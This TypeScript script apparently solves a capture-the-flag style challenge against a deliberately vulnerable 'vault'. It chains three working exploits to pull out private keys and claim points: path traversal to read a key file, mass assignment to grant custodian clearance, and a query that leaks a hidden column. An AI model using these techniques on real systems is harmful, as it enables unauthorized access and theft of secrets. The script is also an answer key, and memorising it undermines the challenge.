// The Tendrelo vault: take tiers 1 to 3 and claim them.
//
// The vault's source ships in the bounty's dev kit, so every step here is read off it rather
// than guessed: each tier has one planted weakness, and each weakness is reached with the
// fewest requests that give it up. Wire bytes are what ranks kits at equal points, so every
// request is written to be as short as the vault's own parser allows.
const BASE = process.env.MAKEFUN_ENV_URL;
if (!BASE) throw new Error('MAKEFUN_ENV_URL is not set');

type Answer = Record<string, any>;

// One request, answered whole before the next is sent: the vault serves them one at a time in
// arrival order, and a replay has to make exactly these calls in exactly this order.
async function call(method: string, target: string, body?: unknown): Promise<Answer> {
  const text = body === undefined ? undefined : JSON.stringify(body);
  const res = await fetch(BASE + target, {
    method,
    headers: text === undefined ? undefined : { 'content-type': 'application/json' },
    body: text,
  });
  return (await res.json()) as Answer;
}

// A key is claimed as a compressed mainnet WIF (52 characters) rather than 64 hex characters,
// which is 12 bytes cheaper in the body of every claim.
async function claim(tier: number, key: string): Promise<boolean> {
  const answer = await call('POST', '/v1/claim', { tier, key });
  return answer.correct === true;
}

// Tier 1: GET /v1/files keeps its name check to a prefix test on the text it was given and
// only then normalizes the joined path, so "public/../" walks back out of public/ and into
// keys/, where the tier's own WIF sits. The patched route normalizes first and compares the
// result against /srv/vault/public/; the unpatched one, which is this vault, does not.
async function takeFileKey(): Promise<string> {
  const answer = await call('GET', '/v1/files?name=public/../keys/tier-01.wif');
  return String(answer.text).trim();
}

// Tier 2: POST /v1/account copies every body key it is given onto the account object unless
// the key is one of the three prototype names, so a clearance sent beside the display name
// lands beside it and nothing else is needed to become a custodian. The patched route writes
// display_name alone; the unpatched one, which is this vault, takes the rest. Custodian
// clearance then opens the sealed custody file, which answers with the tier's WIF itself.
async function takeCustodyKey(): Promise<string> {
  await call('POST', '/v1/account', { display_name: 'a', clearance: 'custodian' });
  const answer = await call('GET', '/v1/custody/sealed');
  return String(answer.sealed.wif);
}

// Tier 3: the query runner checks only the first column named in "show" against the table's
// visible list, so a second column may be the hidden _sealed one and its value comes back in
// the row. The patched runner checks every column; the unpatched one, which is this vault,
// checks shown.slice(0, 1). "plan" is the shortest visible column that names the custodian row
// on its own, and "custody" the shortest value that matches it.
//
// The query is at its floor: 51 characters, the shortest text the tokenizer accepts that still
// matches the custodian row. "accounts" and "where" must stay apart (joined, the tokenizer
// reads one word, "accountswhere", and the table is not found), but expectWord takes the next
// token whole, so the space before "show" is dead weight and the text literal ends the word.
async function takeQueryKey(): Promise<string> {
  const q = 'find accounts where plan="custody"show plan,_sealed';
  const answer = await call('POST', '/v1/query', { q });
  return String(answer.rows[0]._sealed);
}

// The run: one weakness per tier, then one claim each, and nothing else. Requests go one at a
// time, each answered before the next is sent, so a replay makes the same seven calls in the
// same order. The total is printed so a local run says what it did.
async function main(): Promise<void> {
  const takes = [takeFileKey, takeCustodyKey, takeQueryKey];
  const points = [1, 2, 3];
  let score = 0;
  for (let i = 0; i < takes.length; i += 1) {
    const key = await takes[i]();
    if (await claim(i + 1, key)) score += points[i];
  }
  console.log('claimed ' + String(score) + ' of 6 points');
}

await main();
export {};
